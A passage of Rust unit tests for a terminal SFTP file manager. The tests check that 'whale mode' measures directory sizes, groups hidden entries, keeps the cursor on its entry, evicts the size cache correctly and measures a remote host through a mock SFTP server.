            format!("@src/a.rs @app.rs @{}", old.path)
        );
        let (base, paths) = app.basket_paths(false);
        let (md, included, _) = crate::git::build_local_ai_context_bundle(&paths, &base, 1024);
        assert_eq!(included, 3);
        assert!(
            md.contains("### `src/a.rs`") && md.contains("### `app.rs`"),
            "{md}"
        );

        // A server gives no way to resolve links but the directory shown.
        app.sftp.remote_git = app.sftp.local_git.clone();
        app.sftp.remote_staged = app.sftp.local_staged[..1].to_vec();
        assert_eq!(refs(&app, true), "@src/a.rs");

        app.sftp.local_git = None;
        app.sftp.local_staged.truncate(1);
        assert_eq!(refs(&app, false), "@a.rs");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn whale_mode_auto_refreshes_on_cd_tracks_hidden_rollup_and_restores_sort() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("workspace");
        let big = root.join("big_dir");
        let inner_big = big.join("inner_big");
        let inner_small = big.join("inner_small");
        let small = root.join("small_dir");
        let secret = root.join(".secret");
        std::fs::create_dir_all(&inner_big).unwrap();
        std::fs::create_dir_all(&inner_small).unwrap();
        std::fs::create_dir_all(&small).unwrap();
        std::fs::create_dir_all(&secret).unwrap();

        std::fs::write(inner_big.join("a.bin"), vec![1u8; 64 * 1024]).unwrap();
        std::fs::write(inner_small.join("b.bin"), vec![2u8; 4 * 1024]).unwrap();
        std::fs::write(small.join("c.bin"), vec![3u8; 4 * 1024]).unwrap();
        std::fs::write(secret.join("git.pack"), vec![4u8; 128 * 1024]).unwrap();
        std::fs::write(root.join(".dotfile"), vec![5u8; 8 * 1024]).unwrap();
        std::os::unix::fs::symlink(&big, root.join("link_to_big")).unwrap();

        let cfg = dir.path().join("config");
        std::fs::write(&cfg, "Host web\n    HostName 10.0.0.1\n").unwrap();
        let mut app = App::new(Some(cfg)).unwrap();
        app.active_tab = ActiveTab::Sftp;
        app.sftp.local_dir = root.clone();
        app.sftp.refresh_local().unwrap();
        assert_eq!(app.sftp.sort, SftpSort::Name);

        async fn drain_dir_sizes(app: &mut App) {
            let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
            while app.sftp.has_active_dir_size() {
                let ev = tokio::time::timeout_at(deadline, app.event_rx.recv())
                    .await
                    .expect("timed out waiting for dir size")
                    .expect("event channel closed");
                app.handle_async_event(ev);
            }
        }

        // 1) Toggle `w` ON -> measures visible dirs AND hidden dirs automatically.
        press(&mut app, KeyCode::Char('w'));
        assert!(app.sftp.whale_mode);
        assert_eq!(app.sftp.sort, SftpSort::SizeDesc);
        drain_dir_sizes(&mut app).await;

        let big_key = big.to_string_lossy().into_owned();
        let small_key = small.to_string_lossy().into_owned();
        let secret_key = secret.to_string_lossy().into_owned();
        let link_key = root.join("link_to_big").to_string_lossy().into_owned();
        assert!(app.sftp.local_dir_sizes.contains_key(&big_key));
        assert!(app.sftp.local_dir_sizes.contains_key(&small_key));
        assert!(app.sftp.local_dir_sizes.contains_key(&secret_key));
        assert!(
            !app.sftp.local_dir_sizes.contains_key(&link_key),
            "symlink to directory must not be measured"
        );

        // `[hidden] (2)` must be sorted above `big_dir` (128+8 KiB > 64+4 KiB).
        let names: Vec<String> = app
            .sftp
            .visible_local_entries()
            .into_iter()
            .map(|e| e.name.clone())
            .collect();
        assert_eq!(names[0], "..");
        assert_eq!(names[1], "[hidden] (2)");
        assert_eq!(names[2], "big_dir");
        assert_eq!(names[3], "small_dir");

        // `[hidden]` cannot be marked or deleted.
        app.sftp.local_selected = 1;
        press(&mut app, KeyCode::Char(' '));
        assert!(app.sftp.local_marked.is_empty());
        assert!(app.sftp.marked_or_selected_local().is_empty());

        // 2) Navigate into `big_dir` -> children were already pre-cached during the parent scan,
        //    so descending is instant with zero rescan and already sorted largest-first!
        app.sftp.local_selected = 2; // big_dir
        press(&mut app, KeyCode::Enter);
        assert_eq!(app.sftp.local_dir, big);
        assert!(
            !app.sftp.has_active_dir_size(),
            "depth-1 children should be instant from parent pre-cache"
        );
        let child_names: Vec<String> = app
            .sftp
            .visible_local_entries()
            .into_iter()
            .map(|e| e.name.clone())
            .collect();
        assert_eq!(child_names, vec!["..", "inner_big", "inner_small"]);

        // 3) Backspace up to `workspace`, then up again to the unmeasured parent directory ->
        //    entering an uncached directory automatically triggers background measurement!
        press(&mut app, KeyCode::Backspace);
        assert_eq!(app.sftp.local_dir, root);
        assert_eq!(app.sftp.selected_local().unwrap().name, "big_dir");
        let up_names: Vec<String> = app
            .sftp
            .visible_local_entries()
            .into_iter()
            .map(|e| e.name.clone())
            .collect();
        assert_eq!(up_names[1], "[hidden] (2)");
        assert_eq!(up_names[2], "big_dir");

        // Create an unmeasured sibling directory in `dir.path()` and navigate up into `dir.path()`.
        let sibling = dir.path().join("other_branch");
        std::fs::create_dir(&sibling).unwrap();
        std::fs::write(sibling.join("x.bin"), vec![9u8; 32 * 1024]).unwrap();
        press(&mut app, KeyCode::Backspace);
        assert_eq!(app.sftp.local_dir, dir.path());
        assert!(
            app.sftp.has_active_dir_size(),
            "navigating to a directory with unmeasured children must auto-start measurement"
        );
        drain_dir_sizes(&mut app).await;
        assert!(
            app.sftp
                .local_dir_sizes
                .contains_key(&sibling.to_string_lossy().into_owned())
        );

        // Return to `workspace` to test revealing `[hidden]` and F5 refresh.
        let ws_idx = app
            .sftp
            .visible_local_entries()
            .iter()
            .position(|e| e.name == "workspace")
            .unwrap();
        app.sftp.local_selected = ws_idx;
        press(&mut app, KeyCode::Enter);
        assert_eq!(app.sftp.local_dir, root);

        // 4) Press Enter on `[hidden] (2)` -> reveals dotfiles with `.secret` already measured!
        app.sftp.local_selected = 1;
        press(&mut app, KeyCode::Enter);
        assert!(app.sftp.show_hidden);
        assert!(app.sftp.local_hidden_summary.is_none());
        let revealed: Vec<String> = app
            .sftp
            .visible_local_entries()
            .into_iter()
            .map(|e| e.name.clone())
            .collect();
        assert_eq!(revealed[1], ".secret");
        assert!(app.sftp.local_dir_sizes.contains_key(&secret_key));

        // 5) F5 refresh clears cache and auto-remeasures while whale mode is ON.
        press(&mut app, KeyCode::F(5));
        assert!(app.sftp.has_active_dir_size());
        drain_dir_sizes(&mut app).await;
        assert!(app.sftp.local_dir_sizes.contains_key(&big_key));
        assert!(app.sftp.local_dir_sizes.contains_key(&secret_key));

        // 6) Toggle `w` OFF -> restores previous sort (`Name`).
        press(&mut app, KeyCode::Char('w'));
        assert!(!app.sftp.whale_mode);
        assert_eq!(app.sftp.sort, SftpSort::Name);
    }
    async fn drain_sizes(app: &mut App) {
        app.ensure_whale_sizes_current();
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        while app.sftp.has_active_dir_size() {
            let event = tokio::time::timeout_at(deadline, app.event_rx.recv()).await;
            app.handle_async_event(event.expect("sizes never came").unwrap());
        }
    }

    /// Files open in a directory that has the directories `names`, each with a file in it.
    fn app_in_dirs(root: &Path, names: &[&str]) -> App {
        let work = root.join("work");
        for name in names {
            std::fs::create_dir_all(work.join(name)).unwrap();
            std::fs::write(work.join(name).join("f"), "x").unwrap();
        }
        let mut app = two_hosts(root);
        app.open_local_files(work, None);
        app
    }

    fn select(app: &mut App, name: &str) {
        let entries = app.sftp.visible_local_entries();
        app.sftp.local_selected = entries.iter().position(|e| e.name == name).unwrap();
    }

    fn key(dir: &Path, name: &str) -> String {
        dir.join(name).to_string_lossy().into_owned()
    }

    #[test]
    fn the_cursor_stays_on_its_entry_when_sizes_and_sort_change() {
        let tmp = tempfile::tempdir().unwrap();
        let mut app = app_in_dirs(tmp.path(), &["b1", "b2", ".cache"]);
        let work = app.sftp.local_dir.clone();
        for (name, size) in [("b1", 300 << 20), ("b2", 200 << 20)] {
            app.sftp.insert_dir_size(false, key(&work, name), size);
        }
        press(&mut app, KeyCode::Char('w'));
        select(&mut app, "b2");
        let before = app.sftp.local_selected;
        // `[hidden]` goes from below to above.
        app.handle_async_event(AppEvent::DirSizeComputed {
            pane: SftpPane::Local,
            generation: app.sftp.local_dir_size_gen,
            path: key(&work, ".cache"),
            size: Some(5 << 30),
            subdirs: Vec::new(),
        });
        assert_eq!(app.sftp.local_selected, before + 1);
        let selected = |app: &App| app.sftp.selected_local().unwrap().name.clone();
        assert_eq!(selected(&app), "b2");

        app.sftp.forget_local_dir_sizes(&[key(&work, ".cache")]);
        assert_eq!(selected(&app), "b2");
        for action in [
            ActionId::FilesSort,
            ActionId::FilesSort,
            ActionId::FilesToggleHidden,
            ActionId::FilesToggleHidden,
            ActionId::FilesWhaleMode,
            ActionId::FilesWhaleMode,
        ] {
            app.execute_action(action);
            assert_eq!(selected(&app), "b2", "{action:?}");
        }
    }

    #[test]
    fn a_change_only_forgets_the_sizes_that_depend_on_it() {
        let tmp = tempfile::tempdir().unwrap();
        let mut app = app_in_dirs(tmp.path(), &["old", "old/inside", "other", "older"]);
        let work = app.sftp.local_dir.clone();
        let parent = tmp.path().to_string_lossy().into_owned();
        let names = ["old", "old/inside", "other", "older"];
        for path in names.map(|n| key(&work, n)).into_iter().chain([parent]) {
            app.sftp.insert_dir_size(false, path, 1);
        }
        app.execute_confirm_action(DeleteAction::LocalEntries {
            entries: vec![(work.join("old"), "old".into(), true)],
        });
        assert!(!work.join("old").exists());
        let mut left: Vec<&String> = app.sftp.local_dir_sizes.keys().collect();
        left.sort();
        assert_eq!(left, [&key(&work, "older"), &key(&work, "other")]);
    }

    #[test]
    fn a_full_cache_keeps_the_sizes_on_screen() {
        let tmp = tempfile::tempdir().unwrap();
        let mut app = app_in_dirs(tmp.path(), &["a", "b", ".c"]);
        let work = app.sftp.local_dir.clone();
        let listed = ["a", "b", ".c"].map(|n| key(&work, n));
        for path in &listed {
            app.sftp.insert_dir_size(false, path.clone(), 1);
        }
        let max = super::sftp_state::MAX_DIR_SIZE_CACHE;
        let extra = (0..max).map(|i| (format!("/elsewhere/{i}"), 1)).collect();
        app.sftp.insert_extra_dir_sizes(false, extra);
        assert_eq!(app.sftp.local_dir_sizes.len(), max);
        for i in 0..max {
            app.sftp.insert_dir_size(false, format!("/more/{i}"), 1);
            assert!(app.sftp.local_dir_sizes.len() <= max);
        }
        for path in &listed {
            assert!(app.sftp.local_dir_sizes.contains_key(path), "{path}");
        }
    }

    #[test]
    fn local_sizes_are_not_shown_for_a_host() {
        let tmp = tempfile::tempdir().unwrap();
        let mut app = app_in_dirs(tmp.path(), &["a"]);
        app.sftp.insert_dir_size(false, "/var".into(), 1);
        app.sftp.insert_dir_size(true, "/var".into(), 2);
        app.sftp.connecting = true;
        app.sftp.enable_local_dual_pane().unwrap();
        assert_eq!(app.sftp.remote_dir_sizes["/var"], 2);
    }

    #[tokio::test]
    async fn sizes_still_to_count_are_counted_after_an_interruption() {
        let tmp = tempfile::tempdir().unwrap();
        let mut app = app_in_dirs(tmp.path(), &["a", "b", "right/c", "right/d"]);
        let work = app.sftp.local_dir.clone();
        let right = work.join("right");
        app.sftp.enable_local_dual_pane().unwrap();
        app.sftp
            .open_local_dir(SftpPane::Remote, right.clone())
            .unwrap();

        press(&mut app, KeyCode::Char('w'));
        app.swap_local_panes();
        drain_sizes(&mut app).await;
        for name in ["c", "d"] {
            assert!(app.sftp.local_dir_sizes.contains_key(&key(&right, name)));
        }
        for name in ["a", "b"] {
            assert!(app.sftp.remote_dir_sizes.contains_key(&key(&work, name)));
        }

        // The size of one directory, while all are counted.
        press(&mut app, KeyCode::F(5));
        select(&mut app, "c");
        app.trigger_dir_size();
        drain_sizes(&mut app).await;
        for name in ["c", "d"] {
            assert!(app.sftp.local_dir_sizes.contains_key(&key(&right, name)));
        }

        // A search after another.
        for name in ["a", "b"] {
            let mut found = local::list_dir(&work, false, SftpSort::Name).unwrap();
            found.retain(|e| e.name == name);
            app.handle_async_event(AppEvent::FindFinished {
                pane: SftpPane::Local,
                label: name.into(),
                result: Ok((found, false)),
            });
            drain_sizes(&mut app).await;
            assert!(app.sftp.local_dir_sizes.contains_key(&key(&work, name)));
        }
    }

    #[tokio::test]
    async fn a_host_is_measured_once_its_new_listing_is_there() {
        struct Mute;
        impl russh_sftp::server::Handler for Mute {
            type Error = russh_sftp::protocol::StatusCode;
            fn unimplemented(&self) -> Self::Error {
                russh_sftp::protocol::StatusCode::OpUnsupported
            }
        }
        let tmp = tempfile::tempdir().unwrap();
        let mut app = app_in_dirs(tmp.path(), &["a"]);
        let (ours, theirs) = tokio::io::duplex(64 * 1024);
        russh_sftp::server::run(theirs, Mute).await;
        let client = RemoteSftpClient::from_stream("web", ours).await.unwrap();
        app.sftp.remote_alias = Some("web".into());
        app.sftp.remote_client = Some(client);
        app.sftp.remote_dir = "/srv".into();
        let mut dir = app.sftp.local_entries.clone();
        dir.retain(|e| e.name == "a");
        dir[0].path = "/srv/a".into();
        app.sftp.insert_dir_size(true, "/srv/a".into(), 1);
        app.sftp.remote_entries = dir;
        press(&mut app, KeyCode::Char('w'));

        press(&mut app, KeyCode::F(5));
        app.ensure_whale_sizes_current();
        assert!(app.sftp.remote_dir_sizes.is_empty());
        assert!(app.sftp.remote_dir_size_pending.is_empty());
        // Here without the directory: nothing is asked to the host.
        app.handle_async_event(AppEvent::RemoteDirLoaded {
            pane: SftpPane::Remote,
            path: "/srv".into(),
            result: Ok((Vec::new(), Vec::new())),
        });
        assert!(!app.sftp.awaits_listing(SftpPane::Remote));
        let key = app.sftp.whale_measure_key(SftpPane::Remote);
        assert!(key.is_some());
        assert_eq!(app.sftp.remote_whale_measured, key);
    }
}
